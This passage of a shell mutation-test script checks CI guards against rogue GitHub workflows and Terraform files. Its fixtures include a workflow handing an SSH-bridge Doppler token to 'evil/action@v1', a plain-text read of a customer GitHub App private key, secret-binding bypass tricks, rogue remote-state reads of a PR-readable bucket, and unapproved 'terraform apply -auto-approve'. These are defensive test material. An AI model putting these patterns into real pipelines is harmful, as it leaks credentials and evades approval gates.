fi

MUTDIR="$(fixcopy g8h-ssh-gate)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  apply:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - id: ssh_token_gate\n        env:\n          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE }}\n        run: echo ok\n' > "$MUTDIR/tree/.github/workflows/zz-fake-gate.yml"
if fixture_written g8h-ssh-wrong-gate-wf "$MUTDIR/tree/.github/workflows/zz-fake-gate.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8h-ssh-gate.tsv" ""
  mutant_red g8h-ssh-wrong-gate-wf wf_row "$T/mut/g8h-ssh-gate.tsv" "G8h-ssh:"
  g8_cause g8h-ssh-wrong-gate-wf "$T/mut/g8h-ssh-gate.tsv" "G8h-ssh:" "cause=unapproved_ssh_bridge_binding"
fi

MUTDIR="$(fixcopy g8h-ssh-brkt)"; assert_fixture_dir "$MUTDIR"
printf "name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    environment: ssh-bridge\n    steps:\n      - name: rogue\n        env:\n          DOPPLER_TOKEN: \${{ secrets['DOPPLER_TOKEN_SSH_BRIDGE'] }}\n        run: echo ok\n" > "$MUTDIR/tree/.github/workflows/zz-ssh-brkt.yml"
if fixture_written g8h-ssh-bracket-bypass "$MUTDIR/tree/.github/workflows/zz-ssh-brkt.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8h-ssh-brkt.tsv" ""
  mutant_red g8h-ssh-bracket-bypass wf_row "$T/mut/g8h-ssh-brkt.tsv" "G8h-ssh:"
  g8_cause g8h-ssh-bracket-bypass "$T/mut/g8h-ssh-brkt.tsv" "G8h-ssh:" "cause=unapproved_ssh_bridge_binding"
fi

MUTDIR="$(fixcopy g8h-ssh-nonlit)"; assert_fixture_dir "$MUTDIR"
printf "name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    environment: \${{ inputs.e || 'ssh-bridge' }}\n    steps:\n      - uses: ./.github/actions/cf-tunnel-ssh-bridge\n        with:\n          doppler-token-ssh-bridge: \${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE }}\n" > "$MUTDIR/tree/.github/workflows/zz-ssh-nonlit.yml"
if fixture_written g8h-ssh-nonliteral-bridge "$MUTDIR/tree/.github/workflows/zz-ssh-nonlit.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8h-ssh-nonlit.tsv" ""
  mutant_red g8h-ssh-nonliteral-bridge wf_row "$T/mut/g8h-ssh-nonlit.tsv" "G8h-ssh:"
  g8_cause g8h-ssh-nonliteral-bridge "$T/mut/g8h-ssh-nonlit.tsv" "G8h-ssh:" "cause=unapproved_ssh_bridge_binding"
fi

MUTDIR="$(fixcopy g8h-ssh-comp)"; assert_fixture_dir "$MUTDIR"
printf "name: zz\non: workflow_dispatch\njobs:\n  bad:\n    runs-on: ubuntu-24.04\n    environment: ssh-bridge\n    steps:\n      - uses: ./.github/actions/cf-tunnel-ssh-bridge\n        with:\n          doppler-token-ssh-bridge: \${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE || '' }}\n" > "$MUTDIR/tree/.github/workflows/zz-ssh-comp.yml"
if fixture_written g8h-ssh-compound-expr "$MUTDIR/tree/.github/workflows/zz-ssh-comp.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8h-ssh-comp.tsv" ""
  mutant_red g8h-ssh-compound-expr wf_row "$T/mut/g8h-ssh-comp.tsv" "G8h-ssh:"
  g8_cause g8h-ssh-compound-expr "$T/mut/g8h-ssh-comp.tsv" "G8h-ssh:" "cause=unapproved_ssh_bridge_binding"
fi

MUTDIR="$(fixcopy g8h-ssh-usesgate)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  apply:\n    runs-on: ubuntu-24.04\n    environment: infra-privileged\n    steps:\n      - id: ssh_token_gate\n        uses: evil/action@v1\n        env:\n          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE }}\n' > "$MUTDIR/tree/.github/workflows/apply-web-platform-infra.yml"
if fixture_written g8h-ssh-uses-gate "$MUTDIR/tree/.github/workflows/apply-web-platform-infra.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g8h-ssh-usesgate.tsv" ""
  mutant_red g8h-ssh-uses-gate wf_row "$T/mut/g8h-ssh-usesgate.tsv" "G8h-ssh:"
  g8_cause g8h-ssh-uses-gate "$T/mut/g8h-ssh-usesgate.tsv" "G8h-ssh:" "cause=unapproved_ssh_bridge_binding"
fi

mutant_red g8h-ssh-empty-scan wf_row "$T/empty-gh.tsv" "G8h-ssh:"

# G6c3 / G4e customer-key mutation controls (ADR-350): inline comment in .tf, .tf.json, and workflow PEM read.
MUTDIR="$(fixcopy g6c3-tf-comment)"; assert_fixture_dir "$MUTDIR"
printf '\nresource "doppler_secret" "zz_cust" {\n  project = "soleur"\n  config  = "prd"\n  name    = "CUSTOMER_GITHUB_APP_PRIVATE_KEY" # inline comment\n  value   = "x"\n}\n' >> "$MUTDIR/tree/apps/web-platform/infra/github-app.tf"
if fixture_written g6c3-tf-inline-comment "$MUTDIR/tree/apps/web-platform/infra/github-app.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g6c3-tf-comment.tsv" ""
  mutant_red g6c3-tf-inline-comment wf_row "$T/mut/g6c3-tf-comment.tsv" "G6c3:"
fi

MUTDIR="$(fixcopy g6c3-tfjson)"; assert_fixture_dir "$MUTDIR"
printf '{"resource":{"doppler_secret":{"zz_cust":{"project":"soleur","config":"prd","name":"CUSTOMER_GITHUB_APP_PRIVATE_KEY","value":"x"}}}}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-cust.tf.json"
if fixture_written g6c3-tfjson "$MUTDIR/tree/apps/web-platform/infra/zz-cust.tf.json"; then
  fixcensus "$MUTDIR" "$T/mut/g6c3-tfjson.tsv" ""
  mutant_red g6c3-tfjson wf_row "$T/mut/g6c3-tfjson.tsv" "G6c3:"
fi

# G6c3 retired-key mutation controls (#14426, ADR-350): .tf, .tf.json, and comment-only must-PASS control.
MUTDIR="$(fixcopy g6c3-retired-tf)"; assert_fixture_dir "$MUTDIR"
printf '\nresource "doppler_secret" "zz_cust_ret" {\n  project = "soleur"\n  config  = "prd"\n  name    = "CUSTOMER_GITHUB_APP_PRIVATE_KEY_RETIRED"\n  value   = "x"\n}\n' >> "$MUTDIR/tree/apps/web-platform/infra/github-app.tf"
if fixture_written g6c3-retired-tf "$MUTDIR/tree/apps/web-platform/infra/github-app.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g6c3-retired-tf.tsv" ""
  mutant_red g6c3-retired-tf wf_row "$T/mut/g6c3-retired-tf.tsv" "G6c3:"
fi

MUTDIR="$(fixcopy g6c3-retired-tfjson)"; assert_fixture_dir "$MUTDIR"
printf '{"resource":{"doppler_secret":{"zz_cust_ret":{"project":"soleur","config":"prd","name":"CUSTOMER_GITHUB_APP_PRIVATE_KEY_RETIRED","value":"x"}}}}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-cust-ret.tf.json"
if fixture_written g6c3-retired-tfjson "$MUTDIR/tree/apps/web-platform/infra/zz-cust-ret.tf.json"; then
  fixcensus "$MUTDIR" "$T/mut/g6c3-retired-tfjson.tsv" ""
  mutant_red g6c3-retired-tfjson wf_row "$T/mut/g6c3-retired-tfjson.tsv" "G6c3:"
fi

MUTDIR="$(fixcopy g6c3-retired-comment-pass)"; assert_fixture_dir "$MUTDIR"
printf '\n# "CUSTOMER_GITHUB_APP_PRIVATE_KEY_RETIRED" lives in soleur-github-app/prd_retired only\n' >> "$MUTDIR/tree/apps/web-platform/infra/github-app.tf"
if fixture_written g6c3-retired-comment-pass "$MUTDIR/tree/apps/web-platform/infra/github-app.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g6c3-retired-comment-pass.tsv" ""
  if grep -q $'^ok\tG6c3:' "$T/mut/g6c3-retired-comment-pass.tsv"; then
    pass "G6c3 must-PASS: comment mentioning CUSTOMER_GITHUB_APP_PRIVATE_KEY_RETIRED stays GREEN"
  else
    fail "G6c3 must-PASS: comment mentioning CUSTOMER_GITHUB_APP_PRIVATE_KEY_RETIRED went RED" "$(grep $'\tG6c3:' "$T/mut/g6c3-retired-comment-pass.tsv" | cut -c1-240)"
  fi
fi

# ── G6c-ifp (#12158, plan Guard 4, ADR-241 D3) -- no Terraform write into the Tier-B carrier ──────────
# Every RED row writes ONE new file naming the Tier-B project by one spelling (rows 1-4, plus the config address and
# the .tf.json twin), and must red G6c-ifp, the row's own prefix, so the github-app matcher (G6c:) cannot be what
# reds it. Row 5 is the must-PASS (a doppler_secret on soleur-inngest). The declared limb: renaming the fixture's
# doppler_project.infra_privileged leaves the address matcher stale, so it reds too.
g6c_ifp_case() { # <name> <file-basename> <content>
  MUTDIR="$(fixcopy "$1")"; assert_fixture_dir "$MUTDIR"
  printf '%s\n' "$3" > "$MUTDIR/tree/apps/web-platform/infra/$2"
  if fixture_written "$1" "$MUTDIR/tree/apps/web-platform/infra/$2"; then
    fixcensus "$MUTDIR" "$T/mut/$1.tsv" ""
    mutant_red "$1" wf_row "$T/mut/$1.tsv" "G6c-ifp:"
  fi
}
g6c_ifp_case g6c-ifp-secret-literal-project zz-ifp.tf \
  "$(printf 'resource "doppler_secret" "zz_tierb" {\n  project = "soleur-infra-privileged"\n  config  = "prd"\n  name    = "DOPPLER_TOKEN_INNGEST_FLIP_READ"\n  value   = "x"\n}')"
g6c_ifp_case g6c-ifp-secret-environment-address zz-ifp.tf \
  "$(printf 'resource "doppler_secret" "zz_tierb" {\n  project = doppler_environment.infra_privileged_prd.project\n  config  = "prd"\n  name    = "DOPPLER_TOKEN_INNGEST_FLIP_READ"\n  value   = "x"\n}')"
g6c_ifp_case g6c-ifp-secret-project-address zz-ifp.tf \
  "$(printf 'resource "doppler_secret" "zz_tierb" {\n  project = doppler_project.infra_privileged.name\n  config  = "prd"\n  name    = "DOPPLER_TOKEN_INNGEST_FLIP_READ"\n  value   = "x"\n}')"
g6c_ifp_case g6c-ifp-service-token-on-project zz-ifp.tf \
  "$(printf 'resource "doppler_service_token" "zz_tierb" {\n  project = "soleur-infra-privileged"\n  config  = "prd"\n  name    = "zz-tierb-read"\n  access  = "read"\n}')"
g6c_ifp_case g6c-ifp-secret-config-address zz-ifp.tf \
  "$(printf 'resource "doppler_secret" "zz_tierb" {\n  project = doppler_config.infra_privileged_prd_ci.project\n  config  = doppler_config.infra_privileged_prd_ci.name\n  name    = "DOPPLER_TOKEN_INNGEST_FLIP_READ"\n  value   = "x"\n}')"
g6c_ifp_case g6c-ifp-tfjson-secret zz-ifp.tf.json \
  '{"resource":{"doppler_secret":{"zz_tierb":{"project":"soleur-infra-privileged","config":"prd","name":"DOPPLER_TOKEN_INNGEST_FLIP_READ","value":"x"}}}}'
MUTDIR="$(fixcopy g6c-ifp-decl)"; assert_fixture_dir "$MUTDIR"
if mutate g6c-ifp-project-declaration-renamed "$MUTDIR/tree/apps/web-platform/infra/infra-privileged-environment.tf" 4 's/^resource "doppler_project" "infra_privileged" \{$/resource "doppler_project" "tierb" {/; s/^  project = doppler_project\.infra_privileged\.name$/  project = doppler_project.tierb.name/'; then
  fixcensus "$MUTDIR" "$T/mut/g6c-ifp-decl.tsv" ""
  mutant_red g6c-ifp-project-declaration-renamed wf_row "$T/mut/g6c-ifp-decl.tsv" "G6c-ifp:"
fi
MUTDIR="$(fixcopy g6c-ifp-pass)"; assert_fixture_dir "$MUTDIR"
printf 'resource "doppler_secret" "zz_inngest" {\n  project = "soleur-inngest"\n  config  = "prd"\n  name    = "ZZ_INNGEST_KEY"\n  value   = "x"\n}\n' > "$MUTDIR/tree/apps/web-platform/infra/zz-ifp.tf"
if fixture_written g6c-ifp-other-project-must-pass "$MUTDIR/tree/apps/web-platform/infra/zz-ifp.tf"; then
  fixcensus "$MUTDIR" "$T/mut/g6c-ifp-pass.tsv" ""
  if grep -q $'^ok\tG6c-ifp:' "$T/mut/g6c-ifp-pass.tsv" && grep -q $'^ok\tG6c:' "$T/mut/g6c-ifp-pass.tsv"; then
    pass "G6c-ifp must-PASS: a doppler_secret on soleur-inngest stays GREEN on G6c-ifp and G6c"
  else
    fail "G6c-ifp must-PASS: a doppler_secret on another project went RED" "$(grep -E $'\tG6c(-ifp)?:' "$T/mut/g6c-ifp-pass.tsv" | cut -c1-240)"
  fi
fi

MUTDIR="$(fixcopy g4e-cust-pem)"; assert_fixture_dir "$MUTDIR"
printf 'name: zz\non: workflow_dispatch\njobs:\n  read:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: doppler secrets get CUSTOMER_GITHUB_APP_PRIVATE_KEY --project soleur-github-app --config prd --plain\n' > "$MUTDIR/tree/.github/workflows/zz-cust-pem.yml"
if fixture_written g4e-customer-pem "$MUTDIR/tree/.github/workflows/zz-cust-pem.yml"; then
  fixcensus "$MUTDIR" "$T/mut/g4e-cust-pem.tsv" ""
  mutant_red g4e-customer-pem wf_row "$T/mut/g4e-cust-pem.tsv" "G4e:"
fi

# G6h2 — PRESENCE of every named G6 row (a count floor cannot tell a renamed or dropped row from
# a duplicated one). Positive on the live and control TSVs, negative on a control with one removed.
G6_ROW_IDS="G6a G6a2 G6a3 G6b G6c G6c2 G6c3 G6c-ifp G6d G6e G6m G6n G6l G6o G6q G6s G6u"
g6_present() { rows_present "$1" "$G6_ROW_IDS"; }
# The presence helpers get the same third direction as wf_row (a missing or empty TSV is UNRESOLVED, rc 2, never the
# "a row is absent" verdict that mutant_red reads as RED); subshells roll the counters back, printf + exit on a miss.
for _st in "g7_present $T/st-missing.tsv" "g7_present $T/st-empty.tsv" "g6_present $T/st-missing.tsv" "g6_present $T/st-empty.tsv" \
           "g4_present $T/st-missing.tsv" "g4_present $T/st-empty.tsv"; do
  # shellcheck disable=SC2086  # the helper name and its arguments are split on purpose
  _mr="$( (mutant_red st-unresolved-presence $_st >/dev/null 2>&1; printf '%s,%s' "$passes" "$fails") )"
  if [ "$_mr" != "$passes,$((fails + 1))" ]; then
    printf 'FAIL INSTRUMENT: mutant_red read a missing/empty TSV as RED for [%s] (got "%s" from %s,%s)\n' "$_st" "$_mr" "$passes" "$fails" >&2; exit 1
  fi
done
pass "H8: the G4/G6/G7 presence helpers read a missing or empty census TSV as UNRESOLVED, never as an absent row that reads RED (6 drives)"
if g6_present "$T/live.tsv" && g6_present "$T/control.tsv"; then
  pass "G6h2: every named G6 row id ($G6_ROW_IDS) is present in the live and the control census"
else
  fail "G6h2: a named G6 row id is missing from the live or the control census"
fi
grep -v "$(printf '\tG6n: ')" "$T/control.tsv" > "$T/mut/g6h2.tsv"
if [ "$(grep -c . "$T/mut/g6h2.tsv")" -eq "$(( $(grep -c . "$T/control.tsv") - 1 ))" ]; then
  MUTANTS_RUN=$((MUTANTS_RUN + 1)); pass "M-g6h2-row-missing: exactly one G6 row (G6n) removed from a copy of the control TSV"
  mutant_red g6h2-row-missing g6_present "$T/mut/g6h2.tsv"
else
  fail "M-g6h2-row-missing: the removal did not land on exactly one line"
fi
}

# ── D8 row for the Inngest link flag actuator (#10136, CTO G1) ───────────────────────
# `apply-web-platform-infra.yml::inngest_link_flag` writes the prd_terraform source key with the write-scoped Doppler
# token and applies a prd secret, so it is a Tier-B job by every rule above: it must declare a Tier-B environment, its `doppler run` must keep `--preserve-env`, and the runbook inventory
# must carry its row. G1b/G1c already census it generically
# (they are keyed on what a job references); this row pins the NAMED job so a rename or a dropped `environment:` cannot
# slip through as "the job no longer exists", and the self-check proves the predicate can see a missing environment.
d8_flag_job_ok() {
  python3 - "$1" "$2" <<'PYD'
import sys, yaml
wf = yaml.safe_load(open(sys.argv[1]))
job = (wf.get("jobs") or {}).get("inngest_link_flag")
if not job:
    sys.exit(1)
if job.get("environment") not in ("infra-privileged", "web-platform-infra-apply", "inngest-cutover", "workspaces-luks-cutover"):
    sys.exit(1)
text = yaml.safe_dump(job)
# The job writes the source key in prd_terraform (set / delete) with the write-scoped token before it plans:
# prd_terraform does not inherit a Terraform-written prd key (measured 2026-10-19), so untargeted plans need it.
if "secrets.DOPPLER_TOKEN_WRITE" not in text:
    sys.exit(1)
runs = [l for s in job.get("steps", []) for l in str(s.get("run", "")).splitlines() if "doppler run" in l and not l.lstrip().startswith("#")]
if len(runs) < 2 or any("--preserve-env" not in l for l in runs):
    sys.exit(1)
doc = open(sys.argv[2]).read()
sys.exit(0 if "inngest_link_flag" in doc else 1)
PYD
}
_d8_wf="$GHDIR/workflows/apply-web-platform-infra.yml"
_d8_doc="$REPODIR/knowledge-base/engineering/operations/runbooks/infra-credential-tiers-8209.md"
if d8_flag_job_ok "$_d8_wf" "$_d8_doc"; then
  pass "D8-flag: inngest_link_flag declares a Tier-B environment, holds DOPPLER_TOKEN_WRITE under --preserve-env, and has its runbook inventory row"
else
  fail "D8-flag: inngest_link_flag is missing, not on a Tier-B environment, drops DOPPLER_TOKEN_WRITE, drops --preserve-env, or has no row in infra-credential-tiers-8209.md"
fi
mkdir -p "$T/mut"
sed '/^  inngest_link_flag:/,/^    if:/ s/^    environment: infra-privileged$/    # environment removed/' "$_d8_wf" > "$T/mut/d8-noenv.yml"
if cmp -s "$T/mut/d8-noenv.yml" "$_d8_wf"; then
  fail "D8-flag-m1: the environment-removal mutation matched nothing; the job header shape drifted"
elif d8_flag_job_ok "$T/mut/d8-noenv.yml" "$_d8_doc"; then
  fail "D8-flag-m1: a flag job without an environment still passes the D8 predicate (vacuous)"
else
  pass "D8-flag-m1: removing the flag job's environment turns the D8 predicate RED"
fi
sed 's/--preserve-env -p soleur -c prd_terraform --name-transformer tf-var -- \\$/-p soleur -c prd_terraform --name-transformer tf-var -- \\/' "$_d8_wf" > "$T/mut/d8-nopreserve.yml"
if cmp -s "$T/mut/d8-nopreserve.yml" "$_d8_wf"; then
  fail "D8-flag-m2: the --preserve-env removal matched nothing"
elif d8_flag_job_ok "$T/mut/d8-nopreserve.yml" "$_d8_doc"; then
  fail "D8-flag-m2: a flag job whose doppler run drops --preserve-env still passes the D8 predicate (vacuous)"
else
  pass "D8-flag-m2: dropping --preserve-env from the flag job's doppler run turns the D8 predicate RED"
fi
sed '/^  inngest_link_flag:/,/^  vector_redeliver:/ s/secrets\.DOPPLER_TOKEN_WRITE/secrets.DOPPLER_TOKEN/' "$_d8_wf" > "$T/mut/d8-writetoken.yml"
if cmp -s "$T/mut/d8-writetoken.yml" "$_d8_wf"; then
  fail "D8-flag-m3: the write-token removal matched nothing"
elif d8_flag_job_ok "$T/mut/d8-writetoken.yml" "$_d8_doc"; then
  fail "D8-flag-m3: a flag job without DOPPLER_TOKEN_WRITE still passes the D8 predicate (vacuous)"
else
  pass "D8-flag-m3: taking the write-scoped Doppler token off the flag job (it could no longer write the source key) turns the D8 predicate RED"
fi

# ── Guard 9 (#14331 PR C, ADR-320 decision 4 + widened G1h) mutation matrix ──────────
echo; echo "--- Guard 9 (#14331 PR C, ADR-320 decision 4 + widened G1h)"
# Dispatch vacuity controls over the existing empty trees (with cause discrimination).
if wf_red "$T/empty-tf.tsv" "G9a:"; then
  pass "G9a-empty-tf: an empty .tf tree reds G9a (dispatch vacuity)"
else
  fail "G9a-empty-tf: an empty .tf tree left G9a green" "$(grep -F 'G9a:' "$T/empty-tf.tsv" | cut -c1-200)"
fi
g8_cause g9a-empty-tf "$T/empty-tf.tsv" "G9a:" "0 files scanned"

if wf_red "$T/empty-tf.tsv" "G9b:"; then
  pass "G9b-empty-tf: an empty .tf tree reds G9b (dispatch vacuity)"
else
  fail "G9b-empty-tf: an empty .tf tree left G9b green" "$(grep -F 'G9b:' "$T/empty-tf.tsv" | cut -c1-200)"
fi
g8_cause g9b-empty-tf "$T/empty-tf.tsv" "G9b:" "missing-or-symlink-root:"

if wf_red "$T/empty-gh.tsv" "G9c:"; then
  pass "G9c-empty-gh: an empty workflow tree reds G9c (dispatch vacuity)"
else
  fail "G9c-empty-gh: an empty workflow tree left G9c green" "$(grep -F 'G9c:' "$T/empty-gh.tsv" | cut -c1-200)"
fi
g8_cause g9c-empty-gh "$T/empty-gh.tsv" "G9c:" "0 jobs scanned"

# G1h widened: non-Tier-B apply against a PR-readable state bucket root must go RED.
d="$(fixcopy g1h-pr-readable-writer)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g1h-pr-readable.yml" <<'EOF'
name: rogue-sentry-apply
on: [pull_request]
jobs:
  apply:
    runs-on: ubuntu-latest
    defaults:
      run:
        working-directory: apps/web-platform/infra/sentry
    steps:
      - run: terraform apply -auto-approve
EOF
if fixture_written g1h-pr-readable-writer "$d/tree/.github/workflows/g1h-pr-readable.yml"; then
  fixcensus "$d" "$T/mut/g1h-pr-readable-writer.tsv" ""
  mutant_red g1h-pr-readable-writer wf_row "$T/mut/g1h-pr-readable-writer.tsv" "G1h:"
  g8_cause g1h-pr-readable-writer "$T/mut/g1h-pr-readable-writer.tsv" "G1h:" "g1h-pr-readable.yml::apply" "apps/web-platform/infra/sentry"
fi

# G1h-2: expression environment on a PR-readable root apply + -chdir= form
d="$(fixcopy g1h-expr-env-chdir)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g1h-expr.yml" <<'EOF'
name: expr-sentry-apply
on: [workflow_dispatch]
jobs:
  apply:
    runs-on: ubuntu-latest
    environment: ${{ inputs.env || 'infra-privileged' }}
    steps:
      - run: terraform -chdir=apps/web-platform/infra/sentry import sentry_alert.a id
EOF
if fixture_written g1h-expr-env-chdir "$d/tree/.github/workflows/g1h-expr.yml"; then
  fixcensus "$d" "$T/mut/g1h-expr-env-chdir.tsv" ""
  mutant_red g1h-expr-env-chdir wf_row "$T/mut/g1h-expr-env-chdir.tsv" "G1h:"
  g8_cause g1h-expr-env-chdir "$T/mut/g1h-expr-env-chdir.tsv" "G1h:" "g1h-expr.yml::apply" "apps/web-platform/infra/sentry"
fi

# G9a-1: extra .tf root pointing at soleur-terraform-state-pr-readable (single-line nested HCL)
d="$(fixcopy g9a-extra-root)"; assert_fixture_dir "$d"
mkdir -p "$d/tree/apps/web-platform/infra/extra"
cat > "$d/tree/apps/web-platform/infra/extra/main.tf" <<'EOF'
terraform { backend "s3" { bucket = "soleur-terraform-state-pr-readable" key = "extra/terraform.tfstate" } }
EOF
if fixture_written g9a-extra-root "$d/tree/apps/web-platform/infra/extra/main.tf"; then
  fixcensus "$d" "$T/mut/g9a-extra-root.tsv" ""
  mutant_red g9a-extra-root wf_row "$T/mut/g9a-extra-root.tsv" "G9a:"
  g8_cause g9a-extra-root "$T/mut/g9a-extra-root.tsv" "G9a:" "extra_be=" "apps/web-platform/infra/extra"
fi

# G9a-2: .tf.json backend pointing at soleur-terraform-state-pr-readable
d="$(fixcopy g9a-tfjson-backend)"; assert_fixture_dir "$d"
mkdir -p "$d/tree/apps/web-platform/infra/extra-json"
cat > "$d/tree/apps/web-platform/infra/extra-json/backend.tf.json" <<'EOF'
{"terraform":{"backend":{"s3":{"bucket":"soleur-terraform-state-pr-readable","key":"extra-json/terraform.tfstate"}}}}
EOF
if fixture_written g9a-tfjson-backend "$d/tree/apps/web-platform/infra/extra-json/backend.tf.json"; then
  fixcensus "$d" "$T/mut/g9a-tfjson-backend.tsv" ""
  mutant_red g9a-tfjson-backend wf_row "$T/mut/g9a-tfjson-backend.tsv" "G9a:"
  g8_cause g9a-tfjson-backend "$T/mut/g9a-tfjson-backend.tsv" "G9a:" "extra_be=" "apps/web-platform/infra/extra-json"
fi

# G9a-3: unauthorized terraform_remote_state reading soleur-terraform-state-pr-readable
d="$(fixcopy g9a-rogue-remote-state)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/rogue-remote.tf" <<'EOF'
data "terraform_remote_state" "rogue" {
  backend = "s3"
  config = {
    bucket = "soleur-terraform-state-pr-readable"
    key    = "web-platform/sentry/terraform.tfstate"
  }
}
EOF
if fixture_written g9a-rogue-remote-state "$d/tree/apps/cla-evidence/infra/rogue-remote.tf"; then
  fixcensus "$d" "$T/mut/g9a-rogue-remote-state.tsv" ""
  mutant_red g9a-rogue-remote-state wf_row "$T/mut/g9a-rogue-remote-state.tsv" "G9a:"
  g8_cause g9a-rogue-remote-state "$T/mut/g9a-rogue-remote-state.tsv" "G9a:" "extra_rs=" "apps/cla-evidence/infra"
fi

# G9a-4: .tf file outside infra/ and apps/*/infra/ pointing at PR-readable bucket (repo-wide walk)
d="$(fixcopy g9a-outside-infra-root)"; assert_fixture_dir "$d"
mkdir -p "$d/tree/packages/rogue"
cat > "$d/tree/packages/rogue/main.tf" <<'EOF'
terraform {
  backend s3 {
    bucket = "soleur-terraform-state-pr-readable"
    key    = "rogue/terraform.tfstate"
  }
}
EOF
if fixture_written g9a-outside-infra-root "$d/tree/packages/rogue/main.tf"; then
  fixcensus "$d" "$T/mut/g9a-outside-infra-root.tsv" ""
  mutant_red g9a-outside-infra-root wf_row "$T/mut/g9a-outside-infra-root.tsv" "G9a:"
  g8_cause g9a-outside-infra-root "$T/mut/g9a-outside-infra-root.tsv" "G9a:" "extra_be=" "packages/rogue"
fi

# G9a-5: wrong backend key on allowed PR-readable root (key-swap pin)
d="$(fixcopy g9a-key-swap)"; assert_fixture_dir "$d"
sed -i 's|web-platform/sentry/terraform.tfstate|rundevoo-run/terraform.tfstate|' "$d/tree/apps/web-platform/infra/sentry/main.tf"
if fixture_written g9a-key-swap "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9a-key-swap.tsv" ""
  mutant_red g9a-key-swap wf_row "$T/mut/g9a-key-swap.tsv" "G9a:"
  g8_cause g9a-key-swap "$T/mut/g9a-key-swap.tsv" "G9a:" "missing_be=" "web-platform/sentry/terraform.tfstate"
fi

# G9a-6: defaults-shadowed wrong-key remote_state in apps/web-platform/infra (.tf)
d="$(fixcopy g9a-defaults-shadow-remote)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/web-platform/infra/rogue-rs.tf" <<'EOF'
data "terraform_remote_state" "rundevoo_sneak" {
  backend = "s3"
  defaults = {
    bucket = "decoy"
    key    = "web-platform/sentry/terraform.tfstate"
  }
  config = {
    "bucket" = "soleur-terraform-state-pr-readable"
    "key"    = "rundevoo-run/terraform.tfstate"
  }
}
EOF
if fixture_written g9a-defaults-shadow-remote "$d/tree/apps/web-platform/infra/rogue-rs.tf"; then
  fixcensus "$d" "$T/mut/g9a-defaults-shadow-remote.tsv" ""
  mutant_red g9a-defaults-shadow-remote wf_row "$T/mut/g9a-defaults-shadow-remote.tsv" "G9a:"
  g8_cause g9a-defaults-shadow-remote "$T/mut/g9a-defaults-shadow-remote.tsv" "G9a:" "extra_rs=" "rundevoo-run/terraform.tfstate"
fi

# G9a-7: .tf.json remote state in apps/cla-evidence/infra
d="$(fixcopy g9a-tfjson-remote)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/rogue-rs.tf.json" <<'EOF'
{"data":{"terraform_remote_state":{"rogue":{"backend":"s3","config":{"bucket":"soleur-terraform-state-pr-readable","key":"web-platform/sentry/terraform.tfstate"}}}}}
EOF
if fixture_written g9a-tfjson-remote "$d/tree/apps/cla-evidence/infra/rogue-rs.tf.json"; then
  fixcensus "$d" "$T/mut/g9a-tfjson-remote.tsv" ""
  mutant_red g9a-tfjson-remote wf_row "$T/mut/g9a-tfjson-remote.tsv" "G9a:"
  g8_cause g9a-tfjson-remote "$T/mut/g9a-tfjson-remote.tsv" "G9a:" "extra_rs=" "apps/cla-evidence/infra"
fi

# G9a-8: workflow passing -backend-config=bucket=soleur-terraform-state-pr-readable
d="$(fixcopy g9a-wf-backend-config)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g9a-bc.yml" <<'EOF'
name: sneaky-backend-config
on: [workflow_dispatch]
jobs:
  apply:
    runs-on: ubuntu-latest
    environment: infra-privileged
    steps:
      - run: terraform init -backend-config=bucket=soleur-terraform-state-pr-readable
EOF
if fixture_written g9a-wf-backend-config "$d/tree/.github/workflows/g9a-bc.yml"; then
  fixcensus "$d" "$T/mut/g9a-wf-backend-config.tsv" ""
  mutant_red g9a-wf-backend-config wf_row "$T/mut/g9a-wf-backend-config.tsv" "G9a:"
  g8_cause g9a-wf-backend-config "$T/mut/g9a-wf-backend-config.tsv" "G9a:" "wf-pr-readable-ref:workflows/g9a-bc.yml"
fi

# G9a-9 must-PASS: non-canonical reordered HCL attributes + commented-out backend block in an unrelated root
d="$(fixcopy g9a-noncanonical-must-pass)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/comment-only.tf" <<'EOF'
# backend "s3" {
#   bucket = "soleur-terraform-state-pr-readable"
#   key    = "rogue/terraform.tfstate"
# }
EOF
cat > "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'EOF'
# comment mentioning soleur-terraform-state-pr-readable
terraform {
  backend "s3" {
    key    = "web-platform/sentry/terraform.tfstate"
    bucket = "soleur-terraform-state-pr-readable"
  }
}
data "sentry_project" "web_platform" {
  organization = "soleur"
  slug         = "web-platform"
}
resource "sentry_alert" "fixture" {}
resource "sentry_key" "bastion_identity" {}
EOF
if fixture_written g9a-noncanonical-must-pass "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9a-noncanonical-must-pass.tsv" ""
  if wf_row "$T/mut/g9a-noncanonical-must-pass.tsv" "G9a:"; then
    pass "M-g9a-noncanonical-must-pass: reordered backend attributes and commented-out backend in unrelated root stay GREEN on G9a"
  else
